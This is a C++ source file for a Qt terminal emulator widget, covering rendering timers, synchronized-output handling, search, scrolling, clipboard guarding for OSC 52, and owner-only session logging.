#include "terminalwidget.h"
#include "bracketedpaste.h"   // stripBracketedPasteMarkers
#include "claudepromptdetect.h" // ANTS-1993 — permission-prompt structural gate
#include "clipboardguard.h"  // ANTS-1014 — clipboard write funnel
#include "debuglog.h"
#include "dialogchrome.h"     // ANTS-6766 — send-confirmation chrome
#include "futurecallback.h"   // ANTS-8007
#include "hostexec.h"
#include "kittyplaceholder.h"  // ANTS-7203
#include "luaengine.h"  // ANTS-4272 — PluginEvent values
#include "procstat.h"         // fields of /proc/<pid>/stat by name
#include "regexharden.h"     // ANTS-1665 — harden user search / rule patterns
#include "secureio.h"        // ANTS-4456 — ensurePrivateDir / setOwnerOnlyPerms
#include "sessionlogs.h"
#include "selectiontail.h"   // ANTS-5623 — tail-capped selection assembly
#include "shellhistory.h"    // ANTS-5685 — history read on a worker
#include "shellutils.h"      // ANTS-3828 — shellQuote() for pasted file paths
#include "stickycommandtext.h" // ANTS-5027 — sticky-header command text
#include "themes.h"
#include "utf16append.h"     // codepoint → UTF-16, one rule for every line builder
#include "workerthread.h"

#include <climits>
#include <unistd.h>

#include <QImageReader>
#include <QPainter>
#include <QPainterPath>
#include <QUuid>
#include <QTextLayout>
#include <QEvent>
#include <QKeyEvent>
#include <QResizeEvent>
#include <QContextMenuEvent>
#include <QFontMetrics>
#include <QApplication>
#include <QAccessible>          // ANTS-1078 — screen-reader change events
#include <QClipboard>
#include <QMimeData>
#include <QInputMethodEvent>
#include <QMouseEvent>
#include <QPaintEvent>
#include <QLabel>
#include <QHBoxLayout>
#include <QPushButton>
#include <QShortcut>
#include <QMessageBox>
#include <QDialog>
#include <QPointer>
#include <QVBoxLayout>
#include <QMenu>
#include <QDesktopServices>
#include <QHostAddress>
#include <QUrl>
#include <QProcess>
#include <QStandardPaths>
#include <QDir>
#include <QDateTime>
#include <QFileInfo>
#include <QFileDialog>
#include <QJsonObject>
#include <QSplitter>
#include <QPlainTextEdit>
#include <QThread>
#include <QFuture>

#include <algorithm>
#include <cmath>
#include <limits>
#include <numeric>
#include <cstdio>    // ANTS-5134 — the first-paint marker on stderr
#include <memory>
#include <optional>  // lazily built LineColumns maps
#include <utility>   // std::move

namespace {

// ANTS-1148 — pre-scan a VtBatch for `CSI ?2026h` (BSU). Returns
// the index of the batch's last `?2026` when that is a set (finalChar 'h'):
// it enters sync output there and is still in it when the batch ends.
// Otherwise -1. ANTS-7330 — a block
// whose ESU (`?2026l`) is in the same batch was never on screen, since
// nothing paints mid-batch, so it needs no snapshot and no full repaint.
// Other DEC modes set in the same sequence (e.g. `\e[?1004;2026;2031h`)
// match correctly because we scan every value in the params list.
//
// Parameter named `b` (not the conventional `batch`) so the
// reference-style dot access here doesn't trip the
// vtbatch_zero_copy I4 sentinel (which substring-greps for the
// stale smart-pointer dot-access pattern).
std::ptrdiff_t lastSyncBegin(const VtBatch &b) {
    std::ptrdiff_t begin = -1;
    for (std::size_t i = 0; i < b.actions.size(); ++i) {
        const VtAction &a = b.actions[i];
        if (a.type == VtAction::CsiDispatch &&
            a.intermediate == "?" &&
            (a.finalChar == 'h' || a.finalChar == 'l')) {
            for (int p : a.params) {
                if (p == 2026)
                    begin = a.finalChar == 'h' ? static_cast<std::ptrdiff_t>(i) : -1;
            }
        }
    }
    return begin;
}

bool batchEntersSyncOutput(const VtBatch &b) { return lastSyncBegin(b) >= 0; }

// Shift plus one of these scrolls the view (keyPressEvent), so it must not
// snap the view to the bottom first.
bool isShiftScrollKey(int key) {
    return key == Qt::Key_Home || key == Qt::Key_End
        || key == Qt::Key_PageUp || key == Qt::Key_PageDown;
}

// A finished command with output can fold once a later region follows it.
// Paint draws the fold triangle only then, so the menu, click and shortcut
// offer a fold only there too.
bool canFold(const std::vector<PromptRegion> &regions, std::size_t i) {
    const PromptRegion &pr = regions[i];
    return i + 1 < regions.size() && pr.hasOutput && pr.commandEndMs > 0;
}

// Trailing blanks off a lineText line: ' ' only (lineText's padding), or any
// whitespace, tabs and non-breaking spaces included.
void chopTrailingSpaces(QString &s) {
    while (s.endsWith(QLatin1Char(' '))) s.chop(1);
}
void chopTrailingWhitespace(QString &s) {
    while (!s.isEmpty() && s.back().isSpace()) s.chop(1);
}

}  // namespace

static QString logWriteFailed(const QString &path) {
    return TerminalWidget::tr("Session logging stopped: could not write all of %1").arg(path);
}

TerminalWidget::TerminalWidget(QWidget *parent) : QWidget(parent) {
    setFocusPolicy(Qt::StrongFocus);
    setAttribute(Qt::WA_InputMethodEnabled, true);
    setSizePolicy(QSizePolicy::Expanding, QSizePolicy::Expanding);

    // A plain QWidget, not a QOpenGLWidget: GL composition kept
    // repainting the whole window tree, the menubar behind open popups
    // included. QPainter is the only rendering path. History: CHANGELOG 0.7.4.
    setAttribute(Qt::WA_OpaquePaintEvent, true);


    // Pick a good monospace font
    QStringList families = {"JetBrains Mono", "Fira Code", "Source Code Pro",
                            "DejaVu Sans Mono", "Liberation Mono", "Monospace"};
    m_font = QFont(families);
    m_font.setPointSize(11);
    m_font.setStyleHint(QFont::Monospace);
    m_font.setFixedPitch(true);
    m_font.setKerning(false);  // Disable kerning for perfect monospace alignment
    // Enable font features (ligatures)
    m_font.setStyleStrategy(QFont::PreferDefault);

    updateFontMetrics();

    // Initial grid
    m_grid = std::make_unique<TerminalGrid>(24, 80);
    m_grid->setCellPixelSize(m_cellWidth, m_cellHeight);   // ANTS-7034

    // Response callback: DA, CPR, DSR replies go back to PTY only.
    // Under the threaded parse path (0.7.0), PTY writes from this callback cross
    // the GUI → worker thread boundary via ptyWrite().
    m_grid->setResponseCallback([this](const std::string &response) {
        ptyWrite(QByteArray(response.data(), static_cast<int>(response.size())),
                 /*isInput=*/false);
    });

    // Clipboard callback (OSC 52). ANTS-1739 — a dedicated channel,
    // never the PTY response path, so an untrusted clipboard payload
    // cannot be written to the shell. selChar is 'c' (system clipboard)
    // or 'p' (primary selection / X11 middle-click buffer); ANTS-1201
    // routes the selection the shell actually requested. Clipboard
    // mutation stays on the GUI thread.
    m_grid->setClipboardCallback([this](const std::string &data, char selChar) {
        // ANTS-8108 — a program in a pane nobody is typing in must not swap
        // what the user copied.
        if (!m_backgroundClipboardWrites && !hasFocus()) {
            if (!m_clipboardBlockTold) emit clipboardWriteBlocked();
            m_clipboardBlockTold = true;
            return;
        }
        QClipboard::Mode mode = (selChar == 'p')
                                    ? QClipboard::Selection
                                    : QClipboard::Clipboard;
        QString text = QString::fromUtf8(data.data(),
                                         static_cast<int>(data.size()));
        // ANTS-1014 — OSC 52 is the headline exfil vector; funnel
        // through clipboardguard so the 1 MiB cap + NUL strip apply
        // uniformly.
        clipboardguard::writeText(text,
            clipboardguard::Source::UntrustedPty,
            mode);
    });

    // ANTS-1195 — missing-glyph fallback (emoji, CJK, Nerd Font) is left to
    // the font system's own substitution.

    // Cursor blink timer
    m_cursorTimer.setInterval(530);
    connect(&m_cursorTimer, &QTimer::timeout, this, &TerminalWidget::blinkCursor);
    m_cursorTimer.start();

    // Idle notification timer (check every 2 seconds)
    m_idleTimer.setInterval(2000);
    connect(&m_idleTimer, &QTimer::timeout, this, &TerminalWidget::checkIdleNotification);
    m_idleTimer.start();
    m_lastOutputTime.start();

    // Debounced output scan: tells outputReceived listeners (MainWindow, the
    // screen reader) that output arrived, then looks for Claude Code prompts.
    m_claudeDetectTimer.setSingleShot(true);
    m_claudeDetectTimer.setInterval(300);
    connect(&m_claudeDetectTimer, &QTimer::timeout, this, [this] {
        emit outputReceived();
        checkForClaudePermissionPrompt();
    });

    // ANTS-1078 — drive screen-reader change events off the (throttled)
    // output signal. notifyAccessibilityChanged() no-ops when no AT runs.
    connect(this, &TerminalWidget::outputReceived, this, &TerminalWidget::notifyAccessibilityChanged);

    // ANTS-3451 — output-driven repaint pacer (~60 fps). See
    // scheduleCoalescedUpdate(); this only paces repaints triggered by
    // incoming PTY output, not user-interaction repaints.
    m_paintPacer.setSingleShot(true);
    m_paintPacer.setInterval(16);
    connect(&m_paintPacer, &QTimer::timeout, this, [this]() {
        if (m_coalescedUpdatePending) {
            m_coalescedUpdatePending = false;
            issueOutputDamage();
            m_paintPacer.start();  // keep pacing while output keeps arriving
        }
        // else: output settled — let the pacer stay idle so the next
        // batch paints immediately with no added latency.
    });

    // Sync output safety timeout — if sync mode stays on for >500ms
    // (e.g. truncated sequence), force a repaint so the screen isn't frozen
    m_syncTimer.setSingleShot(true);
    m_syncTimer.setInterval(500);
    connect(&m_syncTimer, &QTimer::timeout, this, [this]() {
        if (m_syncOutputActive) {
            m_syncOutputActive = false;
            // ANTS-1148 — drop the snapshot the BSU pre-scan
            // captured. Skip if scroll-up is also holding it
            // (independent consumer; clear would yank the
            // scrolled-up user's frozen-view).
            if (m_scrollOffset == 0 && !m_frozenScreenRows.empty()) {
                clearScreenSnapshot();
            }
            // ANTS-1200 — also force-clear the grid's BSU latch.
            // Without this, next batch's pre-scan re-reads
            // `m_grid->synchronizedOutput()==true` (latch never
            // got ESU), re-arms m_syncOutputActive, restarts
            // this timer → 500 ms flicker loop forever.
            if (m_grid && m_grid->synchronizedOutput()) {
                m_grid->forceClearSynchronizedOutput();
            }
            update();
        }
    });

    // Visual bell flash timer
    m_bellFlashTimer.setSingleShot(true);
    m_bellFlashTimer.setInterval(150);
    connect(&m_bellFlashTimer, &QTimer::timeout, this, [this]() {
        m_bellFlashActive = false;
        update();
    });

    // Bell callback from grid
    m_grid->setBellCallback([this]() { triggerVisualBell(); });
    m_grid->setKittyPictureCallback(
        [this](uint32_t id, const QImage &picture) { emit pictureReceived(id, picture); });

    // Desktop notification callback (OSC 9/777)
    m_grid->setNotifyCallback([this](const QString &title, const QString &body) {
        emit desktopNotification(title, body);
    });

    // Progress reporting callback (OSC 9;4 / ConEmu)
    m_grid->setProgressCallback([this](ProgressState state, int percent) {
        emit progressChanged(static_cast<int>(state), percent);
        update();  // repaint to draw/hide the progress strip
    });

    m_programStatusPacer.setSingleShot(true);
    m_programStatusPacer.setInterval(50);
    connect(&m_programStatusPacer, &QTimer::timeout, this, &TerminalWidget::programStatusChanged);
    m_grid->setProgramStatusCallback([this] { if (!m_programStatusPacer.isActive()) m_programStatusPacer.start(); });

    // 0.6.9 — trigger system bundle: forward shell-integration + iTerm2 hooks
    // out as Qt signals so MainWindow can dispatch them as plugin events.
    m_grid->setCommandFinishedCallback([this](int exitCode, qint64 durationMs) {
        // The ledger has its own bounded queue, independent of plugin bursts.
        const auto &regions = m_grid->promptRegions();
        if (!m_pendingCommand.command.isEmpty() && !regions.empty()
            && regions.back().id == m_historyRegionId && regions.back().fromTabShell) {
            if (lastExitCodeKnown()) m_pendingCommand.exitCode = exitCode;
            m_pendingCommand.durationMs = durationMs;
            if (m_pendingCommand.exitCode.value_or(0) != 0) m_pendingCommand.tail = failureTail();
            emit commandForHistory(std::exchange(m_pendingCommand, {}));
        }
        if (!takeEventBudget(m_commandFinishedBudget)) return;   // ANTS-5079
        emit commandFinished(exitCode, durationMs);
        // ANTS-6654 — per finished command, so a second failure with the
        // same code is reported too.
        if (exitCode != 0) emit commandFailed(exitCode, lastCommandOutput());
    });
    m_grid->setUserVarCallback([this](const QString &name, const QString &value) {
        emit userVarChanged(name, value);
    });

    // 0.7.0 — OSC 133 HMAC verifier surfaces a forgery notification when an
    // untrusted in-terminal process tries to spoof a prompt marker. Throttle
    // is in the grid; we just fan the signal out for MainWindow to render a
    // status-bar warning. Disabled when $ANTS_OSC133_KEY is unset (verifier
    // off, callback never fires).
    m_grid->setOsc133ForgeryCallback([this](int count) {
        emit osc133ForgeryDetected(count);
    });

    // 0.6.13 — grid-mutation trigger actions. Fires on every newLine() in
    // the grid; we look up the finalized row's text and run the subset of
    // trigger rules that mutate the grid (highlight_line / highlight_text /
    // make_hyperlink). Kept separate from checkTriggers() — that one sees
    // raw PTY chunks and can't map matches to grid cells.
    m_grid->setLineCompletionCallback([this](int screenRow) {
        onGridLineCompleted(screenRow);
    });
    // ANTS-4272 — OSC 133 markers that passed the HMAC check reach plugins.
    m_grid->setPromptMarkerCallback([this](char marker, int exitCode) {
        onGridPromptMarker(marker, exitCode);
    });
    // ANTS-4272 — at most one `output` plugin event per 100 ms.
    m_pluginOutputTimer = new QTimer(this);
    m_pluginOutputTimer->setSingleShot(true);
    m_pluginOutputTimer->setInterval(100);
    connect(m_pluginOutputTimer, &QTimer::timeout, this, [this]() {
        emit pluginOutput(m_pluginOutput.take());
    });

    // Smooth scrolling timer (16ms = ~60fps)
    m_smoothScrollTimer.setInterval(16);
    connect(&m_smoothScrollTimer, &QTimer::timeout, this, &TerminalWidget::smoothScrollStep);

    // Selection auto-scroll timer (when dragging past edges)
    m_selectionScrollTimer.setInterval(50);
    connect(&m_selectionScrollTimer, &QTimer::timeout, this, [this]() {
        if (m_selectionScrollDirection != 0 && m_selecting) {
            int delta = m_selectionScrollDirection * 2;
            // Direction convention matches wheelEvent: +offset = older (up), -offset = newer (down).
            // Dragging past top → direction=+1 → offset increases (reveal older).
            // Dragging past bottom → direction=-1 → offset decreases (reveal newer).
            scrollByRows(delta);
            m_selEnd = pixelToCell(m_lastMousePos);
            m_hasSelection = (m_selStart != m_selEnd);
            updateScrollBar();
            update();
        } else {
            m_selectionScrollTimer.stop();
        }
    });

    // Triple-click timer
    m_lastClickTime.start();

    // Performance overlay timer
    m_perfFrameTimer.start();

    // Scrollbar (child widget overlaid on right edge)
    m_scrollBar = new QScrollBar(Qt::Vertical, this);
    m_scrollBar->setMinimum(0);
    m_scrollBar->setMaximum(0);
    m_scrollBar->setValue(0);
    m_scrollBar->setStyleSheet(
        "QScrollBar:vertical { background: transparent; width: 12px; margin: 0; }"
        "QScrollBar::handle:vertical { background: rgba(255,255,255,80); border-radius: 4px; min-height: 20px; margin: 2px; }"
        "QScrollBar::handle:vertical:hover { background: rgba(255,255,255,120); }"
        "QScrollBar::add-line:vertical, QScrollBar::sub-line:vertical { height: 0; }"
        "QScrollBar::add-page:vertical, QScrollBar::sub-page:vertical { background: transparent; }"
    );
    connect(m_scrollBar, &QScrollBar::valueChanged, this, [this](int value) {
        // Scrollbar value 0 = top of scrollback, max = bottom (scrollOffset 0)
        stopSmoothScroll();
        m_scrollOffset = currentView().offsetAt(value);
        // Route through updateScrollBar like every other scroll path, so
        // dragging up captures the frozen-view snapshot and dragging back to
        // the bottom drops it (otherwise the bottom view keeps painting the
        // stale snapshot until the next output batch or key).
        updateScrollBar();
        update();
    });

    // Scroll-to-bottom floating button
    m_scrollToBottomBtn = new QPushButton(this);
    m_scrollToBottomBtn->setText("\u25BC");  // down arrow
    m_scrollToBottomBtn->setObjectName("scrollToBottomBtn");
    m_scrollToBottomBtn->setFixedSize(32, 32);
    m_scrollToBottomBtn->setToolTip("Scroll to bottom");
    m_scrollToBottomBtn->hide();
    // Themed from the active palette by styleScrollToBottomButton (below).
    // Seed it with the grid's current default colours so it is never
    // unstyled before the first applyThemeColors(); the structural
    // padding/size resets it applies are described there (ANTS-1326).
    styleScrollToBottomButton(m_grid->defaultBg(), m_grid->defaultFg(),
                              m_cursorColor, QColor());
    connect(m_scrollToBottomBtn, &QPushButton::clicked, this, [this]() {
        if (claudeTranscriptShown()) ptyWrite("\x1b");  // Esc leaves it
        goToBottom();
        update();
    });

    // ANTS-1330 — floating prompt-jump chips: mouse companions to the
    // Ctrl+Shift+Up/Down keyboard prompt navigation. The click handlers reuse
    // navigatePrompt() (no new lookup/scroll math); theming and positioning
    // reuse styleScrollToBottomButton()/updateScrollToBottomButton(). Each chip
    // is constructed and fully wired before the next is constructed (prev
    // first) so the prompt_jump_chip source-grep test can window each chip's
    // block by its own construction line.
    m_promptPrevBtn = new QPushButton(this);
    m_promptPrevBtn->setText("↑");  // up arrow — previous prompt
    m_promptPrevBtn->setObjectName("promptPrevBtn");
    m_promptPrevBtn->setFixedSize(32, 32);
    m_promptPrevBtn->setToolTip("Jump to previous prompt (Ctrl+Shift+Up)");
    m_promptPrevBtn->hide();
    connect(m_promptPrevBtn, &QPushButton::clicked, this, [this]() {
        navigatePrompt(-1);
    });

    m_promptNextBtn = new QPushButton(this);
    m_promptNextBtn->setText("↓");  // down arrow — next prompt
    m_promptNextBtn->setObjectName("promptNextBtn");
    m_promptNextBtn->setFixedSize(32, 32);
    m_promptNextBtn->setToolTip("Jump to next prompt (Ctrl+Shift+Down)");
    m_promptNextBtn->hide();
    connect(m_promptNextBtn, &QPushButton::clicked, this, [this]() {
        navigatePrompt(1);
    });

    // Re-seed the theme now that the prompt chips exist — the seed above ran
    // before their construction and null-skipped them (styleScrollToBottomButton
    // guards each chip independently).
    styleScrollToBottomButton(m_grid->defaultBg(), m_grid->defaultFg(),
                              m_cursorColor, QColor());

    setMinimumSize(m_cellWidth * 20 + m_padding * 2, m_cellHeight * 5 + m_padding * 2);
    setMouseTracking(true);
    // ANTS-6853 — every tab starts with the text pointer, not Qt's arrow.
    setCursor(Qt::IBeamCursor);

    // Search bar (hidden by default)
    m_searchBar = new QWidget(this);
    m_searchBar->setObjectName("searchBar");
    auto *searchLayout = new QHBoxLayout(m_searchBar);
    searchLayout->setContentsMargins(8, 4, 8, 4);
    searchLayout->setSpacing(6);

    auto *searchIcon = new QLabel("Find:", m_searchBar);
    searchLayout->addWidget(searchIcon);

    m_searchInput = new QLineEdit(m_searchBar);
    m_searchInput->setPlaceholderText("Search...");
    m_searchInput->setMinimumWidth(200);
    searchLayout->addWidget(m_searchInput);

    // Toggle buttons: regex / case-sensitive / whole-word (checkable, compact)
    auto makeToggle = [this](const QString &text, const QString &tip) {
        auto *btn = new QPushButton(text, m_searchBar);
        btn->setCheckable(true);
        btn->setFixedSize(28, 24);
        btn->setToolTip(tip);
        btn->setFocusPolicy(Qt::NoFocus);
        return btn;
    };
    m_searchRegexBtn = makeToggle(".*", "Regex mode (Alt+R)");
    m_searchCaseBtn  = makeToggle("Aa", "Match case (Alt+C)");
    m_searchWordBtn  = makeToggle("Ab", "Whole word (Alt+W)");
    searchLayout->addWidget(m_searchRegexBtn);
    searchLayout->addWidget(m_searchCaseBtn);
    searchLayout->addWidget(m_searchWordBtn);

    m_searchLabel = new QLabel("0/0", m_searchBar);
    searchLayout->addWidget(m_searchLabel);

    auto *prevBtn = new QPushButton("\u25B2", m_searchBar);
    prevBtn->setFixedSize(28, 24);
    prevBtn->setToolTip("Previous (Shift+Enter)");
    searchLayout->addWidget(prevBtn);

    auto *nextBtn = new QPushButton("\u25BC", m_searchBar);
    nextBtn->setFixedSize(28, 24);
    nextBtn->setToolTip("Next (Enter)");
    searchLayout->addWidget(nextBtn);

    auto *closeBtn = new QPushButton("\u2715", m_searchBar);
    closeBtn->setFixedSize(28, 24);
    closeBtn->setToolTip("Close (Escape)");
    searchLayout->addWidget(closeBtn);

    searchLayout->addStretch();
    m_searchBar->hide();

    m_logFlushTimer.setSingleShot(true);
    m_logFlushTimer.setInterval(1000);
    connect(&m_logFlushTimer, &QTimer::timeout, this, [this]() {
        if (m_logFile && !m_logFile->flush())
            stopLogging(logWriteFailed(m_logFile->fileName()));
    });

    // ANTS-3456 — the trailing edge of resizeEvent's settle window.
    m_resizeSettle.setSingleShot(true);
    m_resizeSettle.setInterval(kResizeSettleMs);
    connect(&m_resizeSettle, &QTimer::timeout, this, [this]() {
        if (!m_resizePending) return;
        m_resizePending = false;
        recalcGridSize();
    });

    // ANTS-2000 — coalesce keystrokes. 120 ms is below the ~200 ms at which
    // a pause reads as lag, and above a fast typist's inter-key gap, so a
    // burst costs one scan instead of one per character.
    m_searchDebounce.setSingleShot(true);
    m_searchDebounce.setInterval(120);
    connect(&m_searchDebounce, &QTimer::timeout, this,
            &TerminalWidget::performSearch);
    m_searchScanTimer.setSingleShot(true);
    m_searchScanTimer.setInterval(0);
    connect(&m_searchScanTimer, &QTimer::timeout, this,
            &TerminalWidget::continueSearchScan);
    connect(m_searchInput, &QLineEdit::textChanged, this, [this](const QString &) {
        m_searchDebounce.start();
    });
    connect(m_searchInput, &QLineEdit::returnPressed, this, [this]() {
        // Text typed a moment ago is not searched yet: Enter searches it now.
        if (!m_searchDebounce.isActive()) return searchNext();
        m_searchDebounce.stop();
        performSearch();
    });
    connect(nextBtn, &QPushButton::clicked, this, &TerminalWidget::searchNext);
    connect(prevBtn, &QPushButton::clicked, this, &TerminalWidget::searchPrev);
    connect(closeBtn, &QPushButton::clicked, this, &TerminalWidget::hideSearchBar);

    connect(m_searchRegexBtn, &QPushButton::toggled, this, [this](bool on) {
        m_searchRegexMode = on;
        // An explicit toggle is not a keystroke burst — answer it now, and
        // cancel any pending scan so the two cannot race.
        m_searchDebounce.stop();
        performSearch();
    });
    connect(m_searchCaseBtn, &QPushButton::toggled, this, [this](bool on) {
        m_searchCaseSensitive = on;
        performSearch();
    });
    connect(m_searchWordBtn, &QPushButton::toggled, this, [this](bool on) {
        m_searchWholeWord = on;
        performSearch();
    });

    // Alt+R / Alt+C / Alt+W toggle regex / case / whole-word while the search
    // bar has focus. WidgetWithChildrenShortcut scopes to the search bar so
    // these don't leak to the terminal or other widgets.
    auto addToggleShortcut = [this](const QKeySequence &seq, QPushButton *btn) {
        auto *sc = new QShortcut(seq, m_searchBar);
        sc->setContext(Qt::WidgetWithChildrenShortcut);
        connect(sc, &QShortcut::activated, btn, [btn]() { btn->toggle(); });
    };
    addToggleShortcut(QKeySequence("Alt+R"), m_searchRegexBtn);
    addToggleShortcut(QKeySequence("Alt+C"), m_searchCaseBtn);
    addToggleShortcut(QKeySequence("Alt+W"), m_searchWordBtn);
}

TerminalWidget::~TerminalWidget() {
    // Threaded parse path (0.7.0): stop the worker first so no late
    // batchReady signals arrive at a half-destructed widget.
    // quit() posts an event to the worker's loop; wait() blocks until the
    // loop exits. VtStream was deleteLater-scheduled on finished(), so
    // its dtor runs on the worker thread as the loop exits — which in
    // turn runs ~Pty with the SIGHUP/SIGTERM/SIGKILL child-reap ladder.
    if (m_parseThread) {
        // ANTS-2110 — drop the GUI-side connections first so a batchReady /
        // finished already queued (or emitted during shutdown) is discarded
        // rather than delivered to onVtBatch / onPtyFinished on a
        // half-destructed widget. This is the cheap correctness win
        // regardless of the wait outcome (same UAF class as ANTS-2101/2103).
        if (m_vtStream)
            disconnect(m_vtStream, nullptr, this, nullptr);
        m_parseThread->quit();
        if (!m_parseThread->wait(2000)) {
            // Worker exceeded the deadline — stuck in a PTY read, a long
            // processAction, or a slow ~Pty child-reap ladder. ANTS-5077 —
            // detach it rather than terminate(): terminate() can kill it while
            // it holds a lock, and the GUI then deadlocks on that lock.
            // ~QThread aborts on a still-running thread, so unparent it from
            // this widget and let it delete itself once its loop ends; a
            // thread that finished just now is deleted at once. See
            // tests/features/parse_thread_detach_on_close/spec.md.
            qWarning("TerminalWidget: VtStream worker did not stop within 2s; "
                     "detaching it");
            m_parseThread->setParent(nullptr);
            connect(m_parseThread, &QThread::finished, m_parseThread,
                    &QObject::deleteLater);
            if (m_parseThread->isFinished()) m_parseThread->deleteLater();
            m_parseThread = nullptr;
        }
    }

    if (m_logFile)
        m_logFile->close();
}

void TerminalWidget::updateFontMetrics() {
    QFontMetrics fm(m_font);
    m_cellWidth = fm.horizontalAdvance('M');
    m_cellHeight = fm.height();
    if (m_grid) m_grid->setCellPixelSize(m_cellWidth, m_cellHeight);   // ANTS-7034
    m_fontAscent = fm.ascent();
    m_fontUnderlinePos = fm.underlinePos();
    m_fontLineWidth = std::max(1, fm.lineWidth());

    // Create bold/italic variants (inherit kerning=off from base font)
    m_fontBold = m_font;
    m_fontBold.setBold(true);
    m_fontItalic = m_font;
    m_fontItalic.setItalic(true);
    m_fontBoldItalic = m_font;
    m_fontBoldItalic.setBold(true);
    m_fontBoldItalic.setItalic(true);
    // Ensure kerning is off on all variants
    m_fontBold.setKerning(false);
    m_fontItalic.setKerning(false);
    m_fontBoldItalic.setKerning(false);

    // ANTS-1207 — overlay/badge font variants. Built once here, used
    // (when their respective overlays are visible) in paintEvent
    // without per-frame allocation.
    const int basePt = m_font.pointSize();
    m_badgeFont = m_font;
    m_badgeFont.setPointSize(basePt * 4);
    m_badgeFont.setBold(true);
    m_badgeFont.setKerning(false);
    m_smallFont = m_font;
    m_smallFont.setPointSize(std::max(7, basePt - 2));
    m_smallFont.setKerning(false);
    m_quickSelectFont = m_font;
    m_quickSelectFont.setPointSize(std::max(8, basePt - 1));
    m_quickSelectFont.setBold(true);
    m_quickSelectFont.setKerning(false);
    m_perfFont = m_font;
    m_perfFont.setPointSize(9);
    m_perfFont.setKerning(false);

    // ANTS-3460 — rebuild the overlay QFontMetrics in lockstep with the
    // fonts above so paintEvent's overlays reuse them instead of building
    // a fresh QFontMetrics each frame. fm above is already QFontMetrics(m_font).
    m_fontMetrics = std::move(fm);
    m_smallFontMetrics = QFontMetrics(m_smallFont);
    m_quickSelectFontMetrics = QFontMetrics(m_quickSelectFont);
    m_perfFontMetrics = QFontMetrics(m_perfFont);

    // ANTS-3453 — the shaped-run cache holds layouts shaped in the previous
    // font/ascent; a family or size change makes every cached glyph run and
    // its baseline offset stale, so drop them all.
    m_shapedRunCache.setCellWidth(m_cellWidth);
    m_shapedRunCache.clear();
}

void TerminalWidget::setFontSize(int size) {
    size = qBound(4, size, 48);
    // updateFontMetrics re-derives the styled variants from m_font, which
    // would drop a family set by setBold/Italic/BoldItalicFontFamily on
    // every zoom. Keep those families across the size change.
    const QString boldFamily = m_fontBold.family();
    const QString italicFamily = m_fontItalic.family();
    const QString boldItalicFamily = m_fontBoldItalic.family();
    const QString baseFamily = m_font.family();
    m_font.setPointSize(size);
    updateFontMetrics();
    if (boldFamily != baseFamily) m_fontBold.setFamily(boldFamily);
    if (italicFamily != baseFamily) m_fontItalic.setFamily(italicFamily);
    if (boldItalicFamily != baseFamily) m_fontBoldItalic.setFamily(boldItalicFamily);
    recalcGridSize();
    update();
}

int TerminalWidget::fontSize() const {
    return m_font.pointSize();
}

void TerminalWidget::setMaxScrollback(int lines) {
    m_grid->setMaxScrollback(lines);
}

void TerminalWidget::setMaxScrollbackMib(int mib) {
    m_grid->setMaxScrollbackMib(mib);
}

void TerminalWidget::stopLogging(const QString &message) {
    m_logFile->close();
    m_logFile.reset();
    m_loggingEnabled = false;
    m_logStopped = true;
    emit captureFailed(message);
}

void TerminalWidget::setSessionLogging(bool enabled) {
    if (!enabled) m_logStopped = false;
    if (m_logStopped) return;
    m_loggingEnabled = enabled;
    if (enabled && !m_logFile) {
        const QString dir = SessionLogs::folder();
        // ANTS-4456 — this log is the terminal's whole byte stream: anything
        // a command printed, anything pasted. QDir::mkpath creates at the
        // process umask (0755 on a desktop), which lets any other local user
        // traverse in. ensurePrivateDir makes it 0700 with no
        // create-then-chmod window; secureio.h requires the false return be
        // surfaced, and logging into a directory we could not secure is
        // exactly what this guards.
        if (!ensurePrivateDir(dir)) {
            qWarning("Could not secure log directory %s — session logging off",
                     qPrintable(dir));
            m_loggingEnabled = false;
            emit captureFailed(tr("Session logging is off: could not make %1 private").arg(dir));
            return;
        }
        // ANTS-5237 — the Settings toggle enables every tab in one loop, so
        // every tab gets the same second-resolution stem. NewOnly makes a
        // second opener fail rather than join the file, and the suffix
        // loop gives each tab its own log.
        const QString stem = dir + "/session_"
                             + QDateTime::currentDateTime().toString("yyyyMMdd_HHmmss");
        QString filename = stem + ".log";
        m_logFile = std::make_unique<QFile>(filename);
        bool opened = m_logFile->open(QIODevice::WriteOnly | QIODevice::NewOnly);
        for (int n = 2; !opened && n < 1000 && QFile::exists(filename); ++n) {
            filename = stem + QStringLiteral("_%1.log").arg(n);
            m_logFile->setFileName(filename);
            opened = m_logFile->open(QIODevice::WriteOnly | QIODevice::NewOnly);
        }
        m_logBytes = 0;   // ANTS-6493 — a new log starts a fresh 1 GB
        if (!opened) {
            qWarning("Failed to open log file: %s", qPrintable(filename));
            const QString reason = m_logFile->errorString();
            m_logFile.reset();
            m_loggingEnabled = false;
            emit captureFailed(tr("Session logging is off: could not open %1 (%2)")
                                   .arg(filename, reason));
        } else if (!setOwnerOnlyPerms(*m_logFile)) {
            // Defence in depth behind the 0700 directory above, so the log
            // stays private if that directory is later loosened by hand.
            // ANTS-5151 — the log holds the terminal's byte stream: a log that
            // cannot be made private is not kept, and the user is told.
            qWarning("Could not set owner-only permissions on %s — session "
                     "logging off", qPrintable(filename));
            m_logFile->close();
            QFile::remove(filename);
            m_logFile.reset();
            m_loggingEnabled = false;
            emit captureFailed(tr("Session logging is off: could not make %1 private")
                                   .arg(filename));
        } else {
            SessionLogs::hold(*m_logFile);
        }
    } else if (!enabled && m_logFile) {
        m_logFile->close();
        m_logFile.reset();
    }
}

void TerminalWidget::sendToPty(const QByteArray &data) {
    if (data.isEmpty() || !hasPty()) return;
    m_lastUserKeystrokeMs = QDateTime::currentMSecsSinceEpoch();
    ptyWrite(data);
}

void TerminalWidget::receiveBroadcast(const QByteArray &data, const QKeyEvent *event) {
    if (data.isEmpty() || !hasPty()) return;
    noteDraftKey(event, data);
    ptyWrite(data);
}

void TerminalWidget::notePromptInput() {
    const auto &regions = m_grid->promptRegions();
    if (!regions.empty()) m_inputPrompt = regions.back().id;
}

bool TerminalWidget::atEmptyPrompt() const {
    const auto &regions = m_grid->promptRegions();
    if (regions.empty() || m_grid->altScreenActive() || m_mayHoldDraft) return false;
    const auto &prompt = regions.back();
    const int line = m_grid->scrollbackSize() + m_grid->cursorRow();
    if (!prompt.fromTabShell || !prompt.commandStartMs || prompt.hasOutput || prompt.commandEndMs
        || prompt.id == m_inputPrompt || prompt.endLine != line || prompt.commandStartCol != m_grid->cursorCol())
        return false;
    return lineText(line).mid(lineColumns(line).offsetAt(prompt.commandStartCol)).trimmed().isEmpty();
}

pid_t TerminalWidget::ptyChildPid() const {
    return m_vtStream ? m_vtStream->childPid() : -1;
}

